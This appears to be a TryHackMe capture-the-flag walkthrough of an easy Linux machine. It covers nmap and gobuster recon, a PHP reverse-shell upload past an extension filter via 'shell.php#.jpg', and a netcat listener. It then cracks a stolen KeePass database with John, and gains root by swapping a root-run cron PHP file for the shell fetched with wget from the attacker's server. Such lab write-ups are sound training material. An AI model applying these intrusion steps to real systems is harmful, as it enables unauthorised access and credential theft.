
---
# 1. Overview

```
- Platform - Tryhackme
- Difficulty - Easy
- Operating System - Linux
- Skills Learned - Privilege Escalation
```

---

# 2. Reconnaissance

```
- Lets start the recon with nmap

nmap -sC -sV -A -O -T4 10.48.175.182
Starting Nmap 7.95 ( https://nmap.org ) at 2026-12-16 13:00 IST
Nmap scan report for 10.48.175.182
Host is up (0.018s latency).
Not shown: 996 closed tcp ports (reset)
PORT    STATE SERVICE     VERSION
22/tcp  open  ssh         OpenSSH 8.2p1 Ubuntu 4ubuntu0.13 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey: 
|   3072 2f:8e:48:78:98:05:4b:b2:f2:bf:fe:f6:4b:ca:d0:73 (RSA)
|   256 cd:b3:cb:de:d2:77:f1:e9:a6:fa:da:b9:6c:36:db:b0 (ECDSA)
|_  256 df:29:aa:26:ef:5c:c2:bb:27:85:cc:f8:e9:c8:b3:38 (ED25519)
80/tcp  open  http        Apache httpd 2.4.41 ((Ubuntu))
|_http-server-header: Apache/2.4.41 (Ubuntu)
| http-cookie-flags: 
|   /: 
|     PHPSESSID: 
|_      httponly flag not set
| http-title: Login
|_Requested resource was login.php
139/tcp open  netbios-ssn Samba smbd 4
445/tcp open  netbios-ssn Samba smbd 4
No exact OS matches for host (If you know what OS is running on it, see https://nmap.org/submit/ ).
TCP/IP fingerprint:
OS:SCAN(V=7.95%E=4%D=12/16%OT=22%CT=1%CU=36080%PV=Y%DS=3%DC=T%G=Y%TM=6B223E
OS:2E%P=x86_64-pc-linux-gnu)SEQ(SP=104%GCD=1%ISR=10A%TI=Z%CI=Z%II=I%TS=A)SE
OS:Q(SP=104%GCD=1%ISR=10B%TI=Z%CI=Z%II=I%TS=A)SEQ(SP=105%GCD=1%ISR=107%TI=Z
OS:%CI=Z%II=I%TS=A)SEQ(SP=105%GCD=1%ISR=10A%TI=Z%CI=Z%II=I%TS=A)SEQ(SP=106%
OS:GCD=1%ISR=10C%TI=Z%CI=Z%II=I%TS=A)OPS(O1=M4E8ST11NW7%O2=M4E8ST11NW7%O3=M
OS:4E8NNT11NW7%O4=M4E8ST11NW7%O5=M4E8ST11NW7%O6=M4E8ST11)WIN(W1=F4B3%W2=F4B
OS:3%W3=F4B3%W4=F4B3%W5=F4B3%W6=F4B3)ECN(R=Y%DF=Y%T=40%W=F507%O=M4E8NNSNW7%
OS:CC=Y%Q=)T1(R=Y%DF=Y%T=40%S=O%A=S+%F=AS%RD=0%Q=)T2(R=N)T3(R=N)T4(R=Y%DF=Y
OS:%T=40%W=0%S=A%A=Z%F=R%O=%RD=0%Q=)T5(R=Y%DF=Y%T=40%W=0%S=Z%A=S+%F=AR%O=%R
OS:D=0%Q=)T6(R=Y%DF=Y%T=40%W=0%S=A%A=Z%F=R%O=%RD=0%Q=)T7(R=Y%DF=Y%T=40%W=0%
OS:S=Z%A=S+%F=AR%O=%RD=0%Q=)U1(R=Y%DF=N%T=40%IPL=164%UN=0%RIPL=G%RID=G%RIPC
OS:K=G%RUCK=G%RUD=G)IE(R=Y%DFI=N%T=40%CD=S)

Network Distance: 3 hops
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel

Host script results:
| smb2-time: 
|   date: 2026-12-16T07:30:53
|_  start_date: N/A
|_clock-skew: -1s
|_nbstat: NetBIOS name: , NetBIOS user: <unknown>, NetBIOS MAC: <unknown> (unknown)
| smb2-security-mode: 
|   3:1:1: 
|_    Message signing enabled but not required

TRACEROUTE (using port 1025/tcp)
HOP RTT      ADDRESS
1   23.23 ms 192.168.128.1
2   ...
3   23.93 ms 10.48.175.182

OS and Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 28.12 seconds
```

```
- After visiting the website i ran gobuster to search more directories to increase our attack surface.
```
## - Gobuster result

```
gobuster dir -u "http://10.48.175.182/" -w /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt -t 50 -x js,php,txt,html,git 

===============================================================
Gobuster v3.8
by OJ Reeves (@TheColonial) & Christian Mehlmauer (@firefart)
===============================================================
[+] Url:                     http://10.48.175.182/
[+] Method:                  GET
[+] Threads:                 50
[+] Wordlist:                /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt
[+] Negative Status codes:   404
[+] User Agent:              gobuster/3.8
[+] Extensions:              js,php,txt,html,git
[+] Timeout:                 10s
===============================================================
Starting gobuster in directory enumeration mode
===============================================================
/index.php            (Status: 302) [Size: 0] [--> login.php]
/login.php            (Status: 200) [Size: 848]
/css                  (Status: 301) [Size: 312] [--> http://10.48.175.182/css/]
/logout.php           (Status: 302) [Size: 0] [--> login.php]
/cloud                (Status: 301) [Size: 314] [--> http://10.48.175.182/cloud/]
/server-status        (Status: 403) [Size: 278]
Progress: 1323348 / 1323348 (100.00%)
===============================================================
Finished
===============================================================
```

```
- Head over to the /cloud sub directory and we get a link to upload an external URL.
```

![](https://miro.medium.com/v2/resize:fit:700/1*Dl_qRUpOxXhG5RC9lPmDXQ.png)

### 2. Getting a Shell

```
- Head over to [pentestmonkey](https://github.com/pentestmonkey/php-reverse-shell/blob/master/php-reverse-shell.php) and get a php reverse shell. edit your IP to the IP you are currently using.
```

![](https://miro.medium.com/v2/resize:fit:700/1*2gKMLo6_9Vi4uVGzbIR7xw.png)

```
- I renamed my shell to shell.php. For you to upload the file to the webpage, you need to host/ serve the file first. Open an HTTP server to serve the file and since we are uploading to an HTTP webpage it is only logical to serve it on specific port 80. Use the below command:
```

```
- One more thing, we will need to set up a listener to capture any incoming connection on port 4444. This should be the same port as the one in the shell we crafted earlier.

> nc -lnvp 4444
```

![](https://miro.medium.com/v2/resize:fit:245/1*nUvFH_x2up_IR6k7s9cBKQ.png)

```
- When uploading the shell you will get an error due to the website’s PHP restriction. Luckily we can easily bypass this by adding # and jpg extension

_shell.php_ -> _shell.php#.jpg_
```

![](https://miro.medium.com/v2/resize:fit:700/1*TJYheeguLi6x9Vr-RDQozQ.png)

```
- Now let’s upload the shell.
```

![](https://miro.medium.com/v2/resize:fit:700/1*fos4nFqQpuP2boBlMUOV4Q.png)

```
- On our local machine we see that the shell has been uploaded to the webpage.
```

![](https://miro.medium.com/v2/resize:fit:668/1*Q3IcJTdEsFUCdCxlSVpaJQ.png)

```
- Back at the upload form we notice some changes, this indicate the shell has been uploaded.
```
![](https://miro.medium.com/v2/resize:fit:700/1*oVozI3D-cnenbbRW_xaWbQ.png)

```
- Heading over to the listener we get a shell with which we can interact with. The shell is unstable, let’s stabilize it with the following command:

> python3 -c ‘import pty;pty.spawn(“/bin/bash”)’
```

![](https://miro.medium.com/v2/resize:fit:700/1*ZsP_TNGRB2bl64ZBHkuv0g.png)

```
- I did a bit of looking and in the /var/www/html folder where the webpage files are stored in Linux, I found the login credentials in the login.php file. This was not of much use since we just get a default apache welcome page after login in.

```

![](https://miro.medium.com/v2/resize:fit:700/1*_xOtwzhIklM_cS2aqx0g3g.png)

```
- Another interesting file I found was the dataset.kdbx file. The .kdbx extension simply means the KeePass database derived from the KeePass application used as password storage wherein the passwords are locked inside a highly-encrypted database using a master key file. Read more on [GitHub](https://gist.github.com/lgg/e6ccc6e212d18dd2ecd8a8c116fb1e45), [Keepass](https://keepass.info/news/n120908_2.20.html) and [Fileinfo](https://fileinfo.com/extension/kdbx).
```

![](https://miro.medium.com/v2/resize:fit:309/1*1syZwZBgwCPKbXeF37VKhw.png)

```
- I experienced difficulties trying to download the file to my local machine. I copied the file to the /var/www/html folder for it to appear on the webpage.
```

![](https://miro.medium.com/v2/resize:fit:505/1*MKHDQtJi-Mryk_vxpXePLw.png)

```
- So I went to the webpage and called the file and it downloaded into my local attacking machine.

> [http://Machine_IP/dataset.kdbx](http://machine_ip/dataset.kdbx)

- The file is now on our local machine, we’ll use John the Ripper to crack it.
```

```
First convert the file into a format that John can read, using keepass2john a subset tool of john, execute the command below:

> keepass2john dataset.kdbx > dataset.hash

Now that we have a hash, let's crack it

> John dataset.hash — wordlist=/PATH_TO_WORDLIST
```

![](https://miro.medium.com/v2/resize:fit:700/1*WUwS1bAdA5pQ0isXoNc0Dw.png)

```
We get a password, take not of the key.

Now open the Keepass application to view the contents inside and we find the credentials of a user _sysadmin._
```

![](https://miro.medium.com/v2/resize:fit:700/1*VPnyQHklRhHT0SQ-RofBCA.png)

```
Let’s login into sysadmin’s account via ssh.
```

![](https://miro.medium.com/v2/resize:fit:700/1*_kPAdEb7MvqEAFR_VEjrTA.png)

```
Right there we get the first flag, the _local.txt_ file.
```

![](https://miro.medium.com/v2/resize:fit:700/1*Fyaw69nTqa0ESleV-iTeSA.png)

---
# 4. Privilege Escalation

```
We now have to escalate privileges to get the last flag _proof.txt_
```

![](https://miro.medium.com/v2/resize:fit:690/1*rYiW-IVSLmE1GDOe4Kv16w.png)

```
Searching through the scripts folder and a deeper look into the _script.php_ file we get something interesting, a _backup.inc.php_ file. This file runs as root recursively after a few minutes. By modifying the file we can execute a reverse shell.

Rename the previous shell we had crafted into _backup.inc.php._ You can use this command:

> cp shell.php backup.inc.php

Now that we have the file to replace the one on the shell. Start serving the shell on any preferred port, I used port 8000.

> python3 -m http.server
```

![](https://miro.medium.com/v2/resize:fit:638/1*ysghg4aJChcbWLaR9zCZxw.png)

```
Remember to set up a listener to capture the incoming connection
```

![](https://miro.medium.com/v2/resize:fit:245/1*nUvFH_x2up_IR6k7s9cBKQ.png)

```
Remove the original _backup.inc.php_ then download the crafted one onto the shell using the following command:

> wget http://MACHINE_IP:PORT/_backup.inc.php_
```

![](https://miro.medium.com/v2/resize:fit:700/1*j6_Tx1SiGpcvLOm-z-Slyw.png)

```
Once the file is uploaded give it a few minutes and you’ll get a shell. Use the command I gave earlier to stabilize the shell. As you can see we are now _root_. The final flag proof.txt is there.
```

![](https://miro.medium.com/v2/resize:fit:700/1*XtdlxMy6ojRETDDM_j3yFg.png)

```
Viola ! We are done.
```

